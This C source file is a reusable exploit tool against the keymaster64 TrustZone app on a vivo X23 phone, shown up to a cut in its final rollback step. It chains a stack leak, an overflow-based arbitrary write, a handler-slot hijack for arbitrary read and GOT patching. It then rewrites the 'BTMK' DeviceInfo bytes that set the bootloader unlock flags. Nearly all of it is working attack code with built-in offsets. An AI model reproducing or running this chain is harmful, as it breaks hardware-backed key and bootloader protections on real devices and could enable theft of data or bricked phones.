/*
 * vkm_reusable.c — Reusable vivo keymaster64 non-racing DeviceInfo ('BTMK') read/write tool.
 *
 * Proven on vivo X23 (PD1809 / V1809A, SDM710, keymaster64 osPatchLevel 202105).
 * Chain (single QSEECom session, one clean boot, NO RPMB write in mode 1):
 *   1) HMAC 0x112 stack-leak (non-crashing) -> live keymaster64 PIE base, keymaster64 stays healthy.
 *   2) Clean 0x113 close of remaining HMAC handles -> EC import + 12 opens + abort [6,5] -> self-calibrate
 *      non-crashing EC 0x111 overflow 'aw' handle via marker write to mapped sbuf TZ VA.
 *   3) aw writes AR_FN (base + ar_fn_off) into Table B 0x10b handler slot -> arbitrary read 'ar' via 0xa200.
 *   4) Sequential aw span write patches ONLY GOT qwords (fuse check + shared-buffer wrappers) -> returns 0.
 *   5) Native 0x202 (read) / 0x203 (write) of keymaster 'BTMK' logical LBA 0..7 (4096 bytes) using a TA VA
 *      inside mapped QSEECom sbuf window ABOVE send_raw()'s memset(g_sbuf, 0, 0x4000) region.
 *
 * Modes (from /data/local/tmp/vkm_cfg.bin KV file, or built-in X23 defaults):
 *   mode 1 = READ-ONLY backup of 'BTMK' LBA 0..7 (4096B) -> /data/local/tmp/vkm_btmk_backup.bin
 *   mode 2 = Set unlock flags +0x0d=1, +0x0e=1 (configurable flag offsets) on live 0x202 read,
 *            write via 0x203, read back at fresh buf_ptr and verify ONLY those 2 bytes differ;
 *            on any verify mismatch -> automatic rollback to live original + readback verify.
 *   mode 3 = Restore factory lock flags (+0x0d=0, +0x0e=0) on live read with same verify/rollback.
 *
 * NEVER calls 0x201/0x204/0x209/0x10d/0x10e/0x115/0x116/0x1001..4/0x10001..4. Never writes .text.
 * NEVER calls QSEECom_shutdown_app on live keymaster. C exits cleanly via return from main_entry.
 *
 * Build (WSL):
 *   aarch64-linux-gnu-gcc -nostdlib -O2 -fno-stack-protector -Wno-unused-function \
 *     -Wl,--allow-shlib-undefined -Wl,--unresolved-symbols=ignore-all \
 *     -Wl,-dynamic-linker,/system/bin/linker64 tools/vkm_reusable.c \
 *     research/devlibs/libQSEEComAPI.so research/devlibs/libc.so -o tools/vkm_reusable
 */

typedef unsigned int u32;
typedef unsigned long long u64;
typedef unsigned char u8;

extern int QSEECom_start_app(void **handle, const char *filepath, const char *app_name, u32 sb_size);
extern int QSEECom_send_cmd(void *handle, void *send_buf, u32 sbuf_len, void *resp_buf, u32 rbuf_len);

static long sys3(long n, long a, long b, long c) {
    register long x8 __asm__("x8") = n;
    register long x0 __asm__("x0") = a;
    register long x1 __asm__("x1") = b;
    register long x2 __asm__("x2") = c;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2) : "memory");
    return x0;
}
static long sys6(long n, long a, long b, long c, long d, long e, long f) {
    register long x8 __asm__("x8") = n;
    register long x0 __asm__("x0") = a;
    register long x1 __asm__("x1") = b;
    register long x2 __asm__("x2") = c;
    register long x3 __asm__("x3") = d;
    register long x4 __asm__("x4") = e;
    register long x5 __asm__("x5") = f;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory");
    return x0;
}
#define open(a,b,c) sys3(56, -100, (long)(a), (b)) /* openat */
#define read(fd,b,n) sys3(63, (fd), (long)(b), (n))
#define write(fd,b,n) sys3(64, (fd), (long)(b), (n))
#define close(fd) sys3(57, (fd), 0, 0)
static long sys_getpid(void) { return sys3(172, 0, 0, 0); }

static void *memset(void *d, int c, u64 n) { volatile u8 *p = (volatile u8*)d; for (u64 i = 0; i < n; i++) p[i] = (u8)c; return d; }
static void *memcpy(void *d, const void *s, u64 n) { volatile u8 *p = (volatile u8*)d; const volatile u8 *q = (const volatile u8*)s; for (u64 i = 0; i < n; i++) p[i] = q[i]; return d; }
static int memcmp(const void *a, const void *b, u64 n) { const volatile u8 *p = (const volatile u8*)a, *q = (const volatile u8*)b; for (u64 i = 0; i < n; i++) if (p[i] != q[i]) return (int)p[i] - (int)q[i]; return 0; }

static void flush_range(u8 *p, u64 n) {
    u8 *s = (u8*)((u64)p & ~63ULL);
    u8 *e = p + n;
    for (; s < e; s += 64) __asm__ volatile("dc civac, %0" :: "r"(s) : "memory");
    __asm__ volatile("dsb ish" ::: "memory");
}

/* ---- Logging via raw write to stdout (tag=value for hex, tag<dec> for dec to avoid delimiter ambiguity) ---- */
static void log_s(const char *s) { long n = 0; while (s[n]) n++; write(1, s, n); }
static void log_hex(const char *tag, u64 v) {
    char b[160]; int n = 0, k = 0; while (tag[k] && n < 100) b[n++] = tag[k++];
    b[n++] = '='; b[n++] = '0'; b[n++] = 'x';
    char h[16]; for (int i = 0; i < 16; i++) { int d = (int)((v >> (60 - 4*i)) & 0xf); h[i] = (d < 10) ? ('0' + d) : ('a' + d - 10); }
    int st = 0; while (st < 15 && h[st] == '0') st++;
    for (int i = st; i < 16; i++) b[n++] = h[i];
    b[n++] = '\n'; write(1, b, n);
}
static void log_dec(const char *tag, long v) {
    char b[160]; int n = 0, k = 0; while (tag[k] && n < 100) b[n++] = tag[k++];
    b[n++] = '='; char t[24]; int m = 0;
    unsigned long uv = v < 0 ? (unsigned long)(-v) : (unsigned long)v;
    if (uv == 0) t[m++] = '0';
    while (uv) { t[m++] = '0' + (uv % 10); uv /= 10; }
    if (v < 0) b[n++] = '-';
    while (m > 0) b[n++] = t[--m];
    b[n++] = '\n'; write(1, b, n);
}

/* ---- Config (KV overrides) ---- */
enum {
    K_MODE = 1, K_FLAG_D = 2, K_FLAG_E = 3, K_SBUF_TZ_VA = 4,
    K_AR_FN_OFF = 10, K_SLOT_10B_OFF = 11, K_TABLE_A_OFF = 12,
    K_GOT_FUSE_OFF = 13, K_GOT_SHBUF_FIRST = 14, K_GOT_SHBUF_CNT = 15, K_GADGET_OFF = 16,
    K_LR1_RBUF_OFF = 20, K_LR1_CODE_OFF = 21, K_LR2_RBUF_OFF = 22, K_LR2_CODE_OFF = 23,
    K_LEAK_HI = 24, K_LEAK_P = 25, K_LEAK_DOFF = 26, K_LEAK_BITS = 27,
    K_HMAC_KLEN = 28
};

struct Params {
    u32 mode, flag_d, flag_e;
    u64 sbuf_tz_va;
    u64 ar_fn_off, slot_10b_off, table_a_off, got_fuse_off, got_shbuf_first, got_shbuf_cnt, gadget_off;
    u64 lr1_rbuf_off, lr1_code_off, lr2_rbuf_off, lr2_code_off;
    u32 leak_hi, leak_p, leak_doff, leak_bits, hmac_klen;
};

static struct Params P = {
    1,          /* mode = 1 read-only backup by default (safe default!) */
    0x0d, 0x0e,
    0x9e802000ULL,
    0xa200ULL, 0x2e038ULL, 0x2e8f0ULL,
    0x300e8ULL, 0x30158ULL, 4ULL, 0xba4cULL,
    0xb0ULL, 0x1cd0ULL, 0x130ULL, 0x8e4ULL,
    7, 0xc30, 0x1d0, 0x1200, 124
};

static void load_params(void) {
    u8 buf[4096];
    int fd = open("/data/local/tmp/vkm_cfg.bin", 0, 0);
    if (fd < 0) { log_s("cfg: using built-in defaults\n"); return; }
    long n = read(fd, buf, sizeof(buf)); close(fd);
    if (n < 8) return;
    u32 cnt = *(u32*)(buf + 0);
    if (*(u32*)(buf + 4) != 0x564b4d31U) { log_s("cfg: bad magic, defaults kept\n"); return; }
    if (cnt > (u32)((n - 8) / 16)) cnt = (u32)((n - 8) / 16);
    for (u32 i = 0; i < cnt; i++) {
        u8 *rec = buf + 8 + i * 16;
        u32 key = *(u32*)(rec + 0);
        u64 val = *(u64*)(rec + 8);
        switch (key) {
            case K_MODE: P.mode = (u32)val; break;
            case K_FLAG_D: P.flag_d = (u32)val; break;
            case K_FLAG_E: P.flag_e = (u32)val; break;
            case K_SBUF_TZ_VA: P.sbuf_tz_va = val; break;
            case K_AR_FN_OFF: P.ar_fn_off = val; break;
            case K_SLOT_10B_OFF: P.slot_10b_off = val; break;
            case K_TABLE_A_OFF: P.table_a_off = val; break;
            case K_GOT_FUSE_OFF: P.got_fuse_off = val; break;
            case K_GOT_SHBUF_FIRST: P.got_shbuf_first = val; break;
            case K_GOT_SHBUF_CNT: P.got_shbuf_cnt = val; break;
            case K_GADGET_OFF: P.gadget_off = val; break;
            case K_LR1_RBUF_OFF: P.lr1_rbuf_off = val; break;
            case K_LR1_CODE_OFF: P.lr1_code_off = val; break;
            case K_LR2_RBUF_OFF: P.lr2_rbuf_off = val; break;
            case K_LR2_CODE_OFF: P.lr2_code_off = val; break;
            case K_LEAK_HI: P.leak_hi = (u32)val; break;
            case K_LEAK_P: P.leak_p = (u32)val; break;
            case K_LEAK_DOFF: P.leak_doff = (u32)val; break;
            case K_LEAK_BITS: P.leak_bits = (u32)val; break;
            case K_HMAC_KLEN: P.hmac_klen = (u32)val; break;
        }
    }
    log_dec("cfg_loaded_count", cnt);
    log_hex("mode", P.mode); log_hex("sbuf_tz_va", P.sbuf_tz_va);
}

/* ---- Low-level helpers ---- */
static void *g_h = 0;
static u8 *g_sbuf = 0, *g_rbuf = 0, *g_P = 0;
static u64 g_toks[16];
static int g_open[16];
static u32 g_vkm_kbl = 0;
static u8 g_vkm_KB[1024];

static int send_raw(const u8 *req, u32 clen, u32 rsplen, const u8 *rbuf_init) {
    if (clen <= 0x4000) memset(g_sbuf, 0, 0x4000);
    memcpy(g_sbuf, req, clen);
    if (rbuf_init) memcpy(g_rbuf, rbuf_init, rsplen);
    else memset(g_rbuf, 0xAA, rsplen);
    flush_range(g_sbuf, clen);
    flush_range(g_rbuf, rsplen);
    int ret = QSEECom_send_cmd(g_h, g_sbuf, clen, g_rbuf, rsplen);
    flush_range(g_rbuf, rsplen);
    flush_range(g_sbuf, clen);
    return ret;
}

static int abort113(u64 tok) {
    u8 rq[0x20]; memset(rq, 0, sizeof(rq));
    *(u32*)rq = 0x113; memcpy(rq + 4, &tok, 8);
    int ret = send_raw(rq, 0x20, 0x1000, 0);
    return (ret == 0 && *(u32*)g_rbuf == 0) ? 0 : -1;
}

/* REQ10B_TPL: 0x10b RSA-import template of length 1234, X_OFF=1077, W_OFF=1088, LW=144.
 * Template bytes are taken from km_unlock_v2.c at build time via script generator, or embedded below via header include. */
#include "vkm_req10b_tpl.h"
static u8 g_req10b[REQ10B_LEN];

static void fill_10b_w(u32 X, const u8 w144[144]) {
    memcpy(g_req10b, REQ10B_TPL, REQ10B_LEN);
    memcpy(g_req10b + X_OFF, &X, 4);
    u32 z = 0; memcpy(g_req10b + X_OFF + 4, &z, 4);
    memcpy(g_req10b + W_OFF, w144, 144);
}

static void fill_10b_aw(u32 X, u32 b, u64 target_ptr) {
    u8 w[144]; memset(w, 0, 144);
    *(u32*)(w + (0x1d8 - b)) = 1;
    *(u32*)(w + (0x1dc - b)) = 3;
    *(u32*)(w + (0x1f4 - b)) = 0;
    u64 cv = 0x100000ULL, ov = 0;
    memcpy(w + (0x240 - b), &target_ptr, 8);
    memcpy(w + (0x248 - b), &cv, 8);
    memcpy(w + (0x250 - b), &ov, 8);
    fill_10b_w(X, w);
}

static int send_111(u64 tok, const u8 *data, u32 n) {
    static u8 rq[0x4000];
    memset(rq, 0, 0x40);
    *(u32*)rq = 0x111; memcpy(rq + 4, &tok, 8);
    u32 v20 = 0x40; memcpy(rq + 20, &v20, 4); memcpy(rq + 24, &n, 4);
    if (n > 0) memcpy(rq + 0x40, data, n);
    return send_raw(rq, 0x40 + n, 0x1000, 0);
}

static int read_ar16(u64 T, u8 *out16) {
    static u8 rpre[0x1000];
    u8 s[0x40]; memset(s, 0, sizeof(s)); *(u32*)s = 0x10b;
    memset(rpre, 0, sizeof(rpre));
    memcpy(rpre + 0x208, &T, 8);
    u64 n16 = 16; memcpy(rpre + 0x210, &n16, 8);
    int ret = send_raw(s, 0x40, 0x1000, rpre);
    memcpy(out16, g_sbuf + 0x14, 16);
    return ret;
}

static u64 read_ion_phys_for_pid(void) {
    static char buf[0x20000];
    long fd = open("/sys/kernel/debug/ion/heaps/qsecom", 0, 0);
    if (fd < 0) return 0;
    long tot = 0;
    while (tot < (long)sizeof(buf) - 1) { long n = read(fd, buf + tot, sizeof(buf) - 1 - tot); if (n <= 0) break; tot += n; }
    close(fd); buf[tot] = 0;
    long mm = -1;
    for (long i = 0; i + 10 <= tot; i++) if (buf[i] == 'M' && buf[i+6] == ' ') { mm = i; }
    (void)mm;
    /* Simple scan: find ASCII hex 0x addresses on lines containing our pid number; fallback 0. */
    long pid = sys_getpid();
    for (long ls = 0; ls < tot;) {
        long le = ls; while (le < tot && buf[le] != '\n') le++;
        for (long i = ls; i < le; i++) {
            if (buf[i] == '0' && i + 3 < le && buf[i+1] == 'x') {
                long k = i + 2; u64 a = 0;
                while (k < le && ((buf[k]>='0'&&buf[k]<='9')||(buf[k]>='a'&&buf[k]<='f'))) {
                    char c = buf[k]; a = (a << 4) | (c <= '9' ? c - '0' : c - 'a' + 10); k++;
                }
                if (a >= 0x80000000ULL && a < 0x100000000ULL && (a & 0xfffffULL) == 0) {
                    (void)pid; return a;
                }
            }
        }
        ls = le + 1;
    }
    return 0x9e800000ULL;
}

/* ---- Native 0x202 / 0x203 via safe TA buf_ptr = sbuf_tz_va + offset (offset >= 0x5000) ---- */
static int dev_rw(u32 is_write, u32 off_from_sbuf, u8 data4096_inout[4096]) {
    u64 bp64 = P.sbuf_tz_va + off_from_sbuf;
    u8 *nsp = g_sbuf + off_from_sbuf;
    if (!is_write) { memset(nsp, 0x5A, 0x2000); }
    else { memcpy(nsp, data4096_inout, 4096); }
    flush_range(nsp, 0x2000);
    u8 rq[0x40]; memset(rq, 0, 0x40);
    *(u32*)(rq + 0) = is_write ? 0x203 : 0x202;
    *(u32*)(rq + 4) = (u32)(bp64 & 0xffffffffULL);
    *(u32*)(rq + 8) = 0x1000;
    int r = send_raw(rq, 0x40, 0x1000, 0);
    flush_range(nsp, 0x2000);
    u32 st8 = *(u32*)(g_rbuf + 8);
    log_hex(is_write ? "rw203_bp" : "rw202_bp", bp64);
    log_dec(is_write ? "rw203_ret" : "rw202_ret", r);
    log_hex(is_write ? "rw203_st8" : "rw202_st8", st8);
    if (!is_write) memcpy(data4096_inout, nsp, 4096);
    return (r == 0 && st8 == 0) ? 0 : -1;
}

static int save_file(const char *path, const void *data, u64 n) {
    int fd = open(path, 1 | 64 | 512, 0666); /* O_WRONLY|O_CREAT|O_TRUNC */
    if (fd < 0) return -1;
    long w = write(fd, data, n); close(fd);
    return w == (long)n ? 0 : -1;
}

int main_entry(void) {
    log_s("=== VKM_REUSABLE START ===\n");
    load_params();

    int sr = QSEECom_start_app(&g_h, "/vendor/firmware_mnt/image", "keymaster64", 0x40000);
    log_dec("start_app_sr", sr);
    if (sr != 0 || !g_h) return 1;
    g_P = *(u8**)g_h; g_sbuf = g_P + 0x2000; g_rbuf = g_P + 0x10000;

    /* === 1) Non-crashing HMAC stack leak for live base === */
    static u8 hkb[2048]; u32 hkbl = 0;
    {
        static u8 rq[0x1000]; memset(rq, 0, sizeof(rq));
        u32 klen = P.hmac_klen ? P.hmac_klen : 124;
        if (klen > 200) klen = 200;
        *(u32*)(rq+0) = 0x10b; *(u32*)(rq+4) = 3; *(u32*)(rq+8) = 0x40; *(u32*)(rq+12) = 4;
        *(u32*)(rq+16) = 0x100; *(u32*)(rq+20) = klen;
        *(u32*)(rq+0x40) = 0x10000002; *(u32*)(rq+0x44) = 128; /* ALG = HMAC 128 */
        *(u32*)(rq+0x4c) = 0x20000001; *(u32*)(rq+0x50) = 3;   /* PURPOSE = 3 */
        *(u32*)(rq+0x58) = 0x20000005; *(u32*)(rq+0x5c) = 4;   /* DIGEST = 4 */
        *(u32*)(rq+0x64) = 0x700001f7; *(u32*)(rq+0x68) = 1;   /* KM_TAG_NO_AUTH_REQUIRED = 1 */
        for (u32 j = 0; j < klen; j++) rq[0x100+j] = (u8)(0x31 + (j % 47));
        int r = send_raw(rq, 0x100 + klen, 0x2000, 0);
        u32 r0 = *(u32*)g_rbuf, kbo = *(u32*)(g_rbuf+8), kbl = *(u32*)(g_rbuf+12);
        log_hex("himp_r0", r0); log_hex("himp_kbl", kbl);
        if (r == 0 && r0 == 0 && kbl > 0 && kbl <= sizeof(hkb)) { memcpy(hkb, g_rbuf+kbo, kbl); hkbl = kbl; }
    }
    if (!hkbl) { log_s("HMAC import failed\n"); return 10; }

    for (int i = 0; i < 12; i++) {
        u8 r10f[0x1000]; u32 kb_off=0x20, toff=(kb_off+hkbl+7)&~7u, cmdlen=toff+12+0x40;
        memset(r10f, 0, cmdlen);
        *(u32*)(r10f+0)=0x10f; *(u32*)(r10f+4)=3; *(u32*)(r10f+8)=kb_off; *(u32*)(r10f+12)=hkbl;
        *(u32*)(r10f+16)=toff; *(u32*)(r10f+20)=1;
        memcpy(r10f+kb_off, hkb, hkbl); *(u32*)(r10f+toff)=0x20000005; *(u32*)(r10f+toff+4)=4;
        int r = send_raw(r10f, cmdlen, 0x1000, 0);
        u64 tok = 0; memcpy(&tok, g_rbuf+8, 8);
        g_toks[i] = (r == 0 && *(u32*)g_rbuf == 0) ? tok : 0; g_open[i] = g_toks[i] ? 1 : 0;
    }
    for (int a = 0; a < 2; a++) {
        int idx = a == 0 ? 6 : 5;
        if (g_open[idx] && abort113(g_toks[idx]) == 0) g_open[idx] = 0;
    }

    u8 wA[144]; memset(wA, 0, 144);
    u32 ldoff = P.leak_doff ? P.leak_doff : 0x1d0;
    /* wA[k] lands at D[ldoff + k]: purpose@0x1dc (u32=2), digest@0x1f4 (u32=4), keySize bits@0x230 (u64) */
    if (ldoff > 0x1dc || 0x230ULL - (u64)ldoff + 8ULL > 144ULL || P.leak_hi >= 16 || !g_open[P.leak_hi]) {
        log_s("leak params out of range\n"); return 10;
    }
    *(u32*)(wA + (0x1dc - ldoff)) = 2;
    *(u32*)(wA + (0x1f4 - ldoff)) = 4;
    *(u64*)(wA + (0x230 - ldoff)) = P.leak_bits;
    u32 XA = P.leak_p + ldoff;
    fill_10b_w(XA, wA);
    int rA = send_raw(g_req10b, REQ10B_LEN, 0x2000, 0);
    log_dec("leak_shotA_ret", rA); log_hex("leak_shotA_r0", *(u32*)g_rbuf);
    if (rA != 0 || *(u32*)g_rbuf != 0) return 11;

    u8 r112q[0x40]; memset(r112q, 0, 0x40);
    *(u32*)r112q = 0x112; u64 tokh = g_toks[P.leak_hi]; memcpy(r112q + 4, &tokh, 8);
    int r11 = send_raw(r112q, 0x40, 0x2000, 0);
    g_open[P.leak_hi] = 0; /* 0x112 closes handle on exit */
    u64 lr1 = *(u64*)(g_rbuf + P.lr1_rbuf_off), lr2 = *(u64*)(g_rbuf + P.lr2_rbuf_off);
    u64 b1 = lr1 - P.lr1_code_off, b2 = lr2 - P.lr2_code_off;
    log_dec("leak_r11", r11); log_hex("leak_lr1", lr1); log_hex("leak_lr2", lr2);
    if (r11 != 0 || b1 != b2 || (b1 & 0xfffULL) != 0 || b1 <= 0x100000ULL || b1 >= 0x100000000ULL) {
        log_s("BASE_LEAK_FAIL_ABORT (reboot required to reset keymaster)\n"); return 12;
    }
    u64 base = b1;
    log_hex("LIVE_BASE_LEAKED_OK", base);
    { u64 b8[2] = {base, P.leak_p}; save_file("/data/local/tmp/vkm_base.bin", b8, 16); }

    /* === 2) Close remaining HMAC handles on SAME live instance === */
    for (int i = 0; i < 12; i++) if (g_open[i]) { abort113(g_toks[i]); g_open[i] = 0; }
    {
        u8 q2[0x40]; memset(q2, 0, 0x40); *(u32*)q2 = 0x200;
        int rh = send_raw(q2, 0x40, 0x2000, 0);
        log_dec("mid_health_200_ret", rh);
        if (rh != 0) return 13;
    }

    /* === 3) EC import + 12 opens + abort [6,5] === */
    {
        static u8 req_imp[0x80 + 124]; memset(req_imp, 0, sizeof(req_imp));
        *(u32*)(req_imp + 0) = 0x10b; *(u32*)(req_imp + 4) = 1; *(u32*)(req_imp + 8) = 0x40; *(u32*)(req_imp + 12) = 1;
        *(u32*)(req_imp + 16) = 0x80; *(u32*)(req_imp + 20) = 124;
        *(u32*)(req_imp + 0x40) = 0x10000002; *(u32*)(req_imp + 0x44) = 3;
        u32 hdr[7] = { 0x100, 28, 32, 60, 32, 92, 32 }; memcpy(req_imp + 0x80, hdr, 28);
        for (int i = 0; i < 32; i++) {
            req_imp[0x80 + 28 + i] = (i == 0) ? 0x01 : 0x11;
            req_imp[0x80 + 60 + i] = (i == 0) ? 0x02 : 0x22;
            req_imp[0x80 + 92 + i] = (i == 0) ? 0x03 : 0x33;
        }
        int reti = send_raw(req_imp, sizeof(req_imp), 0x4000, 0);
        u32 kbo = 0, kbl = 0; memcpy(&kbo, g_rbuf+8, 4); memcpy(&kbl, g_rbuf+12, 4);
        if (reti != 0 || *(u32*)g_rbuf != 0 || kbl == 0 || kbl > 1024) return 14;
        g_vkm_kbl = kbl; memcpy(g_vkm_KB, g_rbuf + kbo, kbl);
    }

    int opened = 0;
    for (int i = 0; i < 12; i++) {
        g_open[i] = 0;
        u8 r[0x400]; memset(r, 0, sizeof(r));
        u32 kb_off = 0x20, tag_off = (kb_off + g_vkm_kbl + 7) & ~7u, cl = tag_off + 24 + 0x40;
        *(u32*)(r+0)=0x10f; *(u32*)(r+4)=3; *(u32*)(r+8)=kb_off; *(u32*)(r+12)=g_vkm_kbl; *(u32*)(r+16)=tag_off; *(u32*)(r+20)=2;
        memcpy(r+kb_off, g_vkm_KB, g_vkm_kbl);
        *(u32*)(r+tag_off)=0x10000001; *(u32*)(r+tag_off+4)=3;
        *(u32*)(r+tag_off+12)=0x20000005; *(u32*)(r+tag_off+16)=1;
        int rr = send_raw(r, cl, 0x1000, 0);
        u64 tok = 0; memcpy(&tok, g_rbuf+8, 8);
        if (rr == 0 && *(u32*)g_rbuf == 0 && tok) { g_toks[i] = tok; g_open[i] = 1; opened++; }
    }
    for (int a = 0; a < 2; a++) { int idx = a == 0 ? 6 : 5; if (g_open[idx] && abort113(g_toks[idx]) == 0) g_open[idx] = 0; }
    log_dec("ec_opened_ok", opened);

    /* === 4) Non-crashing aw marker self-calibration === */
    u32 Xcand[512], nx = 0;
    u32 centers[5] = {0xce0, 0x11e0, 0x16e0, 0x1be0, 0x20e0};
    for (int c = 0; c < 5; c++) {
        u32 ctr = centers[c];
        for (int d = 0; d <= 0x200; d += 0x10) {
            if (c > 0 && d > 0x100) break;
            u32 vals[2], nv = 0;
            if (d == 0) vals[nv++] = ctr;
            else { vals[nv++] = (ctr >= d) ? (ctr - d) : 0; vals[nv++] = ctr + d; }
            for (int vi = 0; vi < nv; vi++) {
                u32 v = vals[vi]; int dup = 0;
                for (u32 q = 0; q < nx; q++) if (Xcand[q] == v) dup = 1;
                if (!dup && nx < 512) Xcand[nx++] = v;
            }
        }
    }
    u64 marker_addr = P.sbuf_tz_va + 0x1000ULL;
    volatile u64 *mslot = (volatile u64*)(g_sbuf + 0x1000);
    int hit_ec_i = -1; u32 hit_ec_X = 0;
    for (u32 si = 0; si < nx && hit_ec_i < 0; si++) {
        fill_10b_aw(Xcand[si], 0x1d0, marker_addr);
        int r10 = send_raw(g_req10b, REQ10B_LEN, 0x2000, 0);
        if (r10 != 0 || *(u32*)g_rbuf != 0) break;
        *mslot = 0; flush_range((u8*)mslot, 0x40);
        for (int i = 0; i < 12; i++) {
            if (!g_open[i]) continue;
            u64 mk = 0xcafe000000000000ULL | (u64)i;
            int r111 = send_111(g_toks[i], (const u8*)&mk, 8);
            u32 r0_111 = *(u32*)g_rbuf;
            flush_range((u8*)mslot, 0x40);
            if (r111 != 0) { log_s("aw calibration transport error, aborting safely\n"); return 15; }
            if (*mslot == mk) { hit_ec_i = i; hit_ec_X = Xcand[si]; break; }
            if (r0_111 != 0) g_open[i] = 0;
        }
    }
    if (hit_ec_i < 0) { log_s("AW_CALIBRATION_MISS\n"); return 20; }
    log_dec("aw_hit_i", hit_ec_i); log_hex("aw_hit_X", hit_ec_X);

    /* === 5) Bootstrap Table B 0x10b slot -> AR_FN === */
    u64 SLOT_VA = base + P.slot_10b_off;
    u64 AR_FN_VA = base + P.ar_fn_off;
    fill_10b_aw(hit_ec_X, 0x1d0, SLOT_VA);
    if (send_raw(g_req10b, REQ10B_LEN, 0x2000, 0) != 0 || *(u32*)g_rbuf != 0) return 21;
    u64 hit_tok = g_toks[hit_ec_i];
    if (send_111(hit_tok, (const u8*)&AR_FN_VA, 8) != 0 || *(u32*)g_rbuf != 0) return 22;

    /* Verify ar self-referentially: read back Table B slot via ar -> first qword must equal AR_FN_VA */
    u8 slot_chk[16]; read_ar16(SLOT_VA, slot_chk);
    u64 got_back = 0; memcpy(&got_back, slot_chk, 8);
    log_hex("ar_selftest_slot_val", got_back);
    if (got_back != AR_FN_VA) { log_s("AR_SELFTEST_FAIL\n"); return 23; }
    log_s("AR_ARBITRARY_READ_LIVE_OK\n");

    u8 tbl[384];
    for (int o = 0; o < 384; o += 16) read_ar16(base + P.table_a_off + (u64)o, tbl + o);
    u64 vd_hit = 0;
    for (int s = 0; s < 16; s++) {
        u64 ts = 0, vd = 0; memcpy(&ts, tbl + s*24, 8); memcpy(&vd, tbl + s*24 + 16, 8);
        if (ts == hit_tok && vd != 0) { vd_hit = vd; break; }
    }
    if (!vd_hit) { log_s("vd_hit not found via Table A\n"); return 24; }

    u8 d1[16], d2[16];
    read_ar16(vd_hit + 0x240ULL, d1); read_ar16(vd_hit + 0x250ULL, d2);
    u64 cur_ptr = 0, cur_cap = 0, cur_off = 0;
    memcpy(&cur_ptr, d1, 8); memcpy(&cur_cap, d2, 8); memcpy(&cur_off, d2, 8);
    u64 cur_wr = cur_ptr + cur_off;

    u64 max_slot_end = P.got_shbuf_first + (P.got_shbuf_cnt ? P.got_shbuf_cnt : 4) * 8ULL;
    u64 fuse_end = P.got_fuse_off + 8ULL;
    u64 span_end_off = (max_slot_end > fuse_end) ? max_slot_end : fuse_end;
    u64 GOT_FUSE = base + P.got_fuse_off, GADGET = base + P.gadget_off;

    int got_ok = 0;
    if (cur_wr >= (base + P.slot_10b_off + 8ULL) && cur_wr < span_end_off + base && (span_end_off + base - cur_wr) <= 0x2200ULL && cur_cap >= (span_end_off + base - cur_wr)) {
        static u8 span_buf[0x2200], patch_buf[0x2200];
        u32 span_len = (u32)(span_end_off + base - cur_wr);
        int sok = 1;
        for (u32 o = 0; o < span_len; o += 16) {
            u8 t16[16]; if (read_ar16(cur_wr + o, t16) != 0) sok = 0;
            u32 rem = span_len - o; memcpy(span_buf + o, t16, rem < 16 ? rem : 16);
        }
        if (sok) {
            memcpy(patch_buf, span_buf, span_len);
            memcpy(patch_buf + (u32)(GOT_FUSE - cur_wr), &GADGET, 8);
            for (u64 k = 0; k < (P.got_shbuf_cnt ? P.got_shbuf_cnt : 4); k++) {
                u64 va = base + P.got_shbuf_first + k * 8ULL;
                memcpy(patch_buf + (u32)(va - cur_wr), &GADGET, 8);
            }
            int rbig = send_111(hit_tok, patch_buf, span_len);
            u32 r0b = *(u32*)g_rbuf;
            log_dec("big111_ret", rbig); log_hex("big111_r0", r0b);
            int aok = (rbig == 0 && r0b == 0);
            u8 gc[16];
            read_ar16(GOT_FUSE, gc); u64 v0=0; memcpy(&v0, gc, 8); if (v0 != GADGET) aok = 0;
            for (u64 k = 0; k < (P.got_shbuf_cnt ? P.got_shbuf_cnt : 4); k++) {
                read_ar16(base + P.got_shbuf_first + k*8ULL, gc); u64 vv=0; memcpy(&vv, gc, 8); if (vv != GADGET) aok = 0;
            }
            got_ok = aok;
        }
    }
    log_hex("GOT_ALL_PATCHED_OK", got_ok);
    if (!got_ok) { log_s("GOT patch verification failed, aborting before any device write\n"); return 30; }

    /* === 6) Live 0x202 read into safe offset 0x5000 === */
    static u8 live_orig[4096];
    int r_orig = dev_rw(0, 0x5000, live_orig);
    if (r_orig != 0 || memcmp(live_orig, "ANDROID-BOOT!", 13) != 0) {
        log_s("ORIG_BTMK_READ_OR_MAGIC_CHECK_FAILED_ABORT_NO_WRITE\n");
        save_file("/data/local/tmp/vkm_failed_probe_4096.bin", live_orig, 4096);
        return 31;
    }
    save_file("/data/local/tmp/vkm_btmk_backup.bin", live_orig, 4096);
    log_hex("btmk_orig_0d", live_orig[P.flag_d]); log_hex("btmk_orig_0e", live_orig[P.flag_e]);

    if (P.mode == 1) {
        log_s("VKM_MODE1_READONLY_BACKUP_SAVED_OK\n");
        return 0;
    }

    u8 mod4k[4096]; memcpy(mod4k, live_orig, 4096);
    if (P.mode == 2) { mod4k[P.flag_d] = 1; mod4k[P.flag_e] = 1; }
    else if (P.mode == 3) { mod4k[P.flag_d] = 0; mod4k[P.flag_e] = 0; }
    else { log_s("unknown mode\n"); return 32; }

    int dc = 0, only_de = 1;
    for (int k = 0; k < 4096; k++) if (mod4k[k] != live_orig[k]) { dc++; if ((u32)k != P.flag_d && (u32)k != P.flag_e) only_de = 0; }
    log_dec("mod_diff_cnt", dc); log_dec("mod_diff_only_flags", only_de);
    if (dc != 2 || !only_de) { log_s("DIFF_GUARD_ABORT (flags may already be at target values)\n"); return 32; }

    int wok = (dev_rw(1, 0x5000, mod4k) == 0);
    int vok = 0;
    static u8 vb[4096];
    if (wok && dev_rw(0, 0x7000, vb) == 0) {
        int vd = 0, other = 0;
        for (int k = 0; k < 4096; k++) if (vb[k] != live_orig[k]) { vd++; if ((u32)k != P.flag_d && (u32)k != P.flag_e) other++; }
        log_dec("verify_diff_cnt", vd); log_dec("verify_other_diff", other);
        log_hex("verify_flag_d", vb[P.flag_d]); log_hex("verify_flag_e", vb[P.flag_e]);
        if (vd == 2 && other == 0 && vb[P.flag_d] == mod4k[P.flag_d] && vb[P.flag_e] == mod4k[P.flag_e]) {
            vok = 1; save_file("/data/local/tmp/vkm_verify_readback.bin", vb, 4096);
        }
    }

    if (wok && vok) {
